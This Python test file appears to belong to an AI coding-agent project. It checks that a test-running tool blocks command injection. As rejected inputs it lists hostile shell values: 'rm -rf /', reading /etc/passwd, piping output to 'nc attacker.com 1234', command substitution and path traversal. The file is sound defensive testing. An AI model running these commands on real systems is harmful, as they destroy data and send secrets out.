"""run_tests 测试：重点是命令注入防护。

**安全核心**：模型不能提供任意命令，只能选模板 + 填受控参数。
工具层根本没有自由命令字符串参数。
"""

from __future__ import annotations

import sys
from pathlib import Path

import pytest
from git import Repo

from repopilot.tools.base import ToolContext
from repopilot.tools.impl.run_tests import COMMAND_TEMPLATES, RunTestsTool
from repopilot.workspace.local import LocalWorkspace


@pytest.fixture
def ws(tmp_path: Path) -> LocalWorkspace:
    root = tmp_path / "repo"
    (root / "tests").mkdir(parents=True)
    (root / "tests" / "test_ok.py").write_text(
        "def test_pass():\n    assert True\n\n\ndef test_also_pass():\n    assert 1 == 1\n",
        encoding="utf-8",
    )
    (root / "tests" / "test_bad.py").write_text(
        "def test_fail():\n    assert False, '故意失败'\n", encoding="utf-8"
    )
    (root / "src.py").write_text("def add(a, b):\n    return a + b\n", encoding="utf-8")

    repo = Repo.init(str(root))
    repo.config_writer().set_value("user", "name", "T").release()
    repo.config_writer().set_value("user", "email", "t@e.com").release()
    repo.git.add(A=True)
    repo.git.commit("-m", "init")
    return LocalWorkspace.open_existing(root)


@pytest.fixture
def ctx(ws: LocalWorkspace) -> ToolContext:
    return ToolContext(task_id="t1", phase="verify", workspace=ws, extra={"test_timeout_s": 60.0})


class TestCommandInjectionPrevention:
    """命令注入防护——这是本工具最重要的安全属性。"""

    @pytest.mark.asyncio
    async def test_no_free_command_parameter(self) -> None:
        """输入模型根本没有 command 字段。"""
        from repopilot.tools.impl.run_tests import RunTestsInput

        assert "command" not in RunTestsInput.model_fields
        assert "cmd" not in RunTestsInput.model_fields
        assert "shell" not in RunTestsInput.model_fields

    @pytest.mark.asyncio
    async def test_unknown_template_rejected(self, ctx: ToolContext) -> None:
        result = await RunTestsTool().execute({"template": "rm -rf /"}, ctx)
        assert result.ok is False
        assert result.error is not None
        assert result.error.code == "unknown_template"
        assert "pytest" in (result.error.hint or "")

    @pytest.mark.asyncio
    @pytest.mark.parametrize(
        "malicious_path",
        [
            "tests; rm -rf /",
            "tests && cat /etc/passwd",
            "tests | nc attacker.com 1234",
            "tests`whoami`",
            "tests$(id)",
            "tests > /tmp/out",
            "tests\nrm -rf /",
        ],
    )
    async def test_shell_metacharacters_in_path_rejected(
        self, ctx: ToolContext, malicious_path: str
    ) -> None:
        """路径中的 shell 元字符必须被拒绝（即使不用 shell 也应拒绝）。"""
        result = await RunTestsTool().execute({"paths": [malicious_path]}, ctx)
        assert result.ok is False
        assert result.error is not None
        assert result.error.code in ("unsafe_test_path", "invalid_arguments")

    @pytest.mark.asyncio
    async def test_parent_traversal_in_path_rejected(self, ctx: ToolContext) -> None:
        result = await RunTestsTool().execute({"paths": ["../../etc"]}, ctx)
        assert result.ok is False
        assert result.error is not None
        assert result.error.code == "parent_traversal_rejected"

    @pytest.mark.asyncio
    async def test_malicious_keyword_rejected(self, ctx: ToolContext) -> None:
        result = await RunTestsTool().execute({"keyword": "test; rm -rf /"}, ctx)
        assert result.ok is False
        assert result.error is not None
        assert result.error.code == "unsafe_keyword"

    @pytest.mark.asyncio
    async def test_templates_are_fixed(self) -> None:
        """模板必须是固定的 argv 列表，不含 shell 解释。"""
        for name, argv in COMMAND_TEMPLATES.items():
            assert isinstance(argv, list)
            assert all(isinstance(a, str) for a in argv)
            # 不应含 shell 元字符
            joined = " ".join(argv)
            for meta in (";", "|", "&", ">", "<", "`", "$("):
                assert meta not in joined, f"模板 {name} 含 shell 元字符 {meta}"

    @pytest.mark.asyncio
    async def test_extra_argument_rejected(self, ctx: ToolContext) -> None:
        """模型不能通过额外字段注入。"""
        result = await RunTestsTool().execute({"template": "pytest", "command": "rm -rf /"}, ctx)
        assert result.error is not None
        assert result.error.code == "invalid_arguments"


class TestNormalExecution:
    @pytest.mark.asyncio
    async def test_passing_tests(self, ctx: ToolContext) -> None:
        result = await RunTestsTool().execute(
            {"template": "pytest", "paths": ["tests/test_ok.py"]}, ctx
        )
        assert result.ok is True
        assert result.data is not None
        assert result.data.passed is True
        assert result.data.exit_code == 0

    @pytest.mark.asyncio
    async def test_failing_tests_reported(self, ctx: ToolContext) -> None:
        result = await RunTestsTool().execute(
            {"template": "pytest", "paths": ["tests/test_bad.py"], "fail_fast": False},
            ctx,
        )
        assert result.data is not None
        assert result.data.passed is False
        assert result.data.exit_code != 0
        assert result.data.tests_failed is not None and result.data.tests_failed >= 1

    @pytest.mark.asyncio
    async def test_failure_details_extracted(self, ctx: ToolContext) -> None:
        """失败用例必须被结构化提取（不是整份日志倾倒）。"""
        result = await RunTestsTool().execute(
            {"template": "pytest", "paths": ["tests/test_bad.py"], "fail_fast": False},
            ctx,
        )
        assert result.data is not None
        assert len(result.data.failures) >= 1
        assert any("test_fail" in f.test_id for f in result.data.failures)

    @pytest.mark.asyncio
    async def test_keyword_filter(self, ctx: ToolContext) -> None:
        result = await RunTestsTool().execute(
            {"template": "pytest", "paths": ["tests"], "keyword": "test_pass"}, ctx
        )
        assert result.data is not None
        assert result.data.passed is True

    @pytest.mark.asyncio
    async def test_compileall_template(self, ctx: ToolContext) -> None:
        """语法检查模板：无需测试依赖。"""
        result = await RunTestsTool().execute({"template": "compileall", "paths": ["src.py"]}, ctx)
        assert result.data is not None
        assert result.data.exit_code == 0

    @pytest.mark.asyncio
    async def test_duration_recorded(self, ctx: ToolContext) -> None:
        result = await RunTestsTool().execute(
            {"template": "pytest", "paths": ["tests/test_ok.py"]}, ctx
        )
        assert result.data is not None
        assert result.data.duration_s >= 0

    @pytest.mark.asyncio
    async def test_command_recorded(self, ctx: ToolContext) -> None:
        """实际执行的命令必须可审计。"""
        result = await RunTestsTool().execute({"template": "pytest"}, ctx)
        assert result.data is not None
        assert "pytest" in result.data.command

    @pytest.mark.asyncio
    async def test_output_truncation(self, ctx: ToolContext) -> None:
        result = await RunTestsTool().execute({"template": "pytest", "max_output_chars": 500}, ctx)
        assert result.data is not None
        # 截断标记可能为 True（输出超 500 字符时）
        assert isinstance(result.data.truncated, bool)

    @pytest.mark.asyncio
    async def test_nonexistent_path_graceful(self, ctx: ToolContext) -> None:
        """路径不存在时 pytest 自己报错，不应让工具崩溃。"""
        result = await RunTestsTool().execute({"paths": ["nonexistent_dir"]}, ctx)
        assert result.ok is True  # 工具本身成功执行
        assert result.data is not None
        assert result.data.passed is False  # 但测试失败

    @pytest.mark.asyncio
    async def test_timeout_handled(self, ws: LocalWorkspace) -> None:
        """超时必须被杀并明确报告。"""
        (ws.root / "tests" / "test_slow.py").write_text(
            "import time\n\n\ndef test_slow():\n    time.sleep(30)\n", encoding="utf-8"
        )
        ctx = ToolContext(task_id="t1", phase="verify", workspace=ws, extra={"test_timeout_s": 2.0})
        result = await RunTestsTool().execute({"paths": ["tests/test_slow.py"]}, ctx)
        assert result.data is not None
        assert result.data.timed_out is True
        assert result.data.passed is False


class TestEnvironment:
    @pytest.mark.asyncio
    async def test_no_bytecode_pollution(self, ctx: ToolContext, ws: LocalWorkspace) -> None:
        """测试不应在工作区留下 __pycache__（避免污染 diff）。"""
        await RunTestsTool().execute({"template": "pytest", "paths": ["tests/test_ok.py"]}, ctx)
        # PYTHONDONTWRITEBYTECODE=1 应阻止字节码生成
        pycache = list(ws.root.rglob("__pycache__"))
        # pytest 自己的缓存可能存在，但不应有 .pyc 污染源码目录
        pyc_in_tests = list((ws.root / "tests").rglob("*.pyc"))
        assert pyc_in_tests == []
        _ = pycache

    @pytest.mark.asyncio
    async def test_no_color_codes(self, ctx: ToolContext) -> None:
        """输出不应含 ANSI 颜色码（便于解析）。"""
        result = await RunTestsTool().execute(
            {"template": "pytest", "paths": ["tests/test_bad.py"], "fail_fast": False},
            ctx,
        )
        assert result.data is not None
        combined = result.data.stdout + result.data.stderr
        assert "\x1b[" not in combined


class TestExecutorInjection:
    """验证执行器可插拔——这是 Phase 2 接入 Docker 的接缝。"""

    @pytest.mark.asyncio
    async def test_injected_executor_is_used(self, ctx: ToolContext) -> None:
        """注入的执行器必须被实际调用，而不是被默认 LocalExecutor 忽略。"""
        from dataclasses import dataclass

        from repopilot.workspace.execution import CommandResult

        @dataclass
        class _RecordingExecutor:
            calls: list[list[str]]

            def run(self, argv: list[str], *, cwd: Path, timeout_s: float) -> CommandResult:
                self.calls.append(argv)
                return CommandResult(
                    exit_code=0,
                    stdout="5 passed in 0.1s",
                    stderr="",
                    duration_s=0.1,
                )

        recorder = _RecordingExecutor(calls=[])
        ctx.extra["executor"] = recorder

        result = await RunTestsTool().execute(
            {"template": "pytest", "paths": ["tests/test_ok.py"]}, ctx
        )

        assert result.ok
        assert result.data is not None
        assert result.data.passed
        assert result.data.tests_passed == 5
        assert len(recorder.calls) == 1
        assert recorder.calls[0][:3] == [sys.executable, "-m", "pytest"]
